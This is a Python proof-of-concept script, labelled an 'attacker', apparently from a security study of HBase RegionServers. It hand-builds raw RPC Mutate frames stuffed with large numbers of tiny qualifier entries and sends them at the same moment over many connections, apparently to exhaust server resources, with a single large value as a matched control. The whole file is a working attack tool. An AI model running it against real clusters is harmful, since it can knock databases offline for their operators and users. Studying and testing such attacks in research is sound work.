#!/usr/bin/env python3
"""hbase:B4 attacker (design §2.6): raw-RPC ClientService.Mutate frames, standard library only.

Request param = MutateRequest{ region = REGION_NAME "x", mutation = MutationProto{ row "r", PUT,
  column_value = ColumnValue{ family "f", qualifier_value x N = (12 00) x N } } }       (--n N)
or the matched control: the same frame with ONE QualifierValue{ value = V bytes of 'a' }  (--value V).

All --conns connections are opened, sent the preamble and ConnectionHeader, and acknowledged by one tiny probe call
(call id 1, N = 1; the server sends no ConnectionHeader response under simple auth, so the probe's
NotServingRegionException is the acknowledgement). A barrier then releases every sender at once (call id 2).
Each connection has a reader thread that logs every response frame (epoch ms, call id, exception class) or the
socket error. Output: one line per event, '<epoch ms> <conn> <event> ...'.
"""
import argparse, re, socket, struct, sys, threading, time

EXC = re.compile(rb"((?:org\.apache\.hadoop\.hbase|java\.lang|java\.io)\.[A-Za-z.$]+(?:Exception|Error))")
LOCK = threading.Lock()


def log(*a):
    with LOCK:
        print(int(time.time() * 1000), *a, flush=True)


def varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def ld(tag, payload):  # length-delimited field
    return bytes([tag]) + varint(len(payload)) + payload


def conn_header(user):
    ui = ld(0x0A, user.encode())                       # UserInformation{effective_user(1)}
    return ld(0x0A, ui) + ld(0x12, b"ClientService")   # ConnectionHeader{user_info(1), service_name(2)}


def req_header(call_id):
    return bytes([0x08]) + varint(call_id) + ld(0x1A, b"Mutate") + b"\x20\x01"


def frame_parts(call_id, n=None, value=None):
    """Return (list of byte chunks forming the frame incl. its 4-byte length, T, N)."""
    if value is None:
        body = b"\x12\x00" * n if n < 2_000_000 else None   # big bodies built by the caller once (shared)
        cv_elems_len = 2 * n
    else:
        qv = ld(0x12, b"a" * value)                         # QualifierValue{value(2)}
        body = ld(0x12, qv)
        cv_elems_len = len(body)
    cv_prefix = ld(0x0A, b"f")
    lc = len(cv_prefix) + cv_elems_len
    col_hdr = bytes([0x1A]) + varint(lc) + cv_prefix
    mut_prefix = ld(0x0A, b"r") + b"\x10\x02"
    lm = len(mut_prefix) + len(col_hdr) + cv_elems_len
    region = ld(0x0A, b"\x08\x01" + ld(0x12, b"x"))
    mut_hdr = bytes([0x12]) + varint(lm) + mut_prefix + col_hdr
    lp = len(region) + len(mut_hdr) + cv_elems_len
    rh = req_header(call_id)
    head = varint(len(rh)) + rh + varint(lp) + region + mut_hdr
    t = len(head) + cv_elems_len
    return struct.pack(">I", t) + head, body, t, (n if value is None else 1)


BIG = {}


def big_body(n):
    if n not in BIG:
        BIG[n] = memoryview(b"\x12\x00" * n)
    return BIG[n]


def build(call_id, n=None, value=None):
    pre, body, t, nn = frame_parts(call_id, n, value)
    if body is None:
        body = big_body(n)
    return pre, body, t, nn


def read_exact(s, k):
    buf = bytearray()
    while len(buf) < k:
        c = s.recv(k - len(buf))
        if not c:
            raise EOFError("EOF")
        buf += c
    return bytes(buf)


def read_varint(b, i):
    shift = v = 0
    while True:
        x = b[i]; i += 1
        v |= (x & 0x7F) << shift
        if not x & 0x80:
            return v, i
        shift += 7


def reader(idx, s, acks, done):
    try:
        while True:
            ln = struct.unpack(">I", read_exact(s, 4))[0]
            fr = read_exact(s, ln)
            hl, i = read_varint(fr, 0)
            hdr = fr[i:i + hl]
            cid = None
            if hdr[:1] == b"\x08":
                cid, _ = read_varint(hdr, 1)
            m = EXC.search(fr)
            exc = m.group(1).decode() if m else "OK"
            msg = ""
            if m:
                j = fr.find(b"B4-I1")
                if j >= 0:
                    msg = fr[j:j + 160].split(b"\n")[0].decode(errors="replace")
            log(idx, "RESPONSE", f"call={cid}", f"len={ln}", exc, msg)
            if cid == 1:
                acks[idx].set()
            elif cid == 2:
                done[idx].set()
    except Exception as e:  # noqa: BLE001
        log(idx, "SOCKET_END", type(e).__name__, str(e)[:120])
        acks[idx].set(); done[idx].set()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="localhost")
    ap.add_argument("--port", type=int, default=16020)
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--n", type=int)
    g.add_argument("--value", type=int)
    ap.add_argument("--conns", type=int, default=1)
    ap.add_argument("--user", default="attacker")
    ap.add_argument("--wait", type=float, default=3600, help="seconds to wait for responses after sending")
    ap.add_argument("--dry", action="store_true", help="print T and N, write nothing")
    a = ap.parse_args()
    pre, body, t, n = build(2, a.n, a.value)
    log("-", "FRAME", f"T={t}", f"N={n}", f"value={a.value}", f"conns={a.conns}", f"wire_total={a.conns * (t + 4)}")
    if a.dry:
        if a.n is not None and a.n <= 1000:
            sys.stdout.write((pre + bytes(body)).hex() + "\n")
        return
    k = a.conns
    socks, acks, done = [], [threading.Event() for _ in range(k)], [threading.Event() for _ in range(k)]
    ppre, pbody, pt, _ = build(1, n=1)
    probe = ppre + bytes(pbody)
    for i in range(k):
        s = socket.create_connection((a.host, a.port))
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        ch = conn_header(a.user)
        s.sendall(b"HBas\x00\x50" + struct.pack(">I", len(ch)) + ch + probe)
        log(i, "CONNECT", f"local={s.getsockname()[1]}")
        threading.Thread(target=reader, args=(i, s, acks, done), daemon=True).start()
        socks.append(s)
    for i in range(k):
        if not acks[i].wait(60):
            log(i, "PROBE_TIMEOUT")
    barrier = threading.Barrier(k)

    def sender(i):
        barrier.wait()
        log(i, "SEND_START")
        try:
            socks[i].sendall(pre)
            socks[i].sendall(body)
            log(i, "SEND_END")
        except Exception as e:  # noqa: BLE001
            log(i, "SEND_ERROR", type(e).__name__, str(e)[:120])
            done[i].set()

    th = [threading.Thread(target=sender, args=(i,)) for i in range(k)]
    for x in th:
        x.start()
    for x in th:
        x.join()
    log("-", "ALL_SENT")
    end = time.time() + a.wait
    for i in range(k):
        done[i].wait(max(0.0, end - time.time()))
    log("-", "CLIENT_END", f"answered={sum(e.is_set() for e in done)}/{k}")
    for s in socks:
        try:
            s.close()
        except OSError:
            pass


if __name__ == "__main__":
    main()
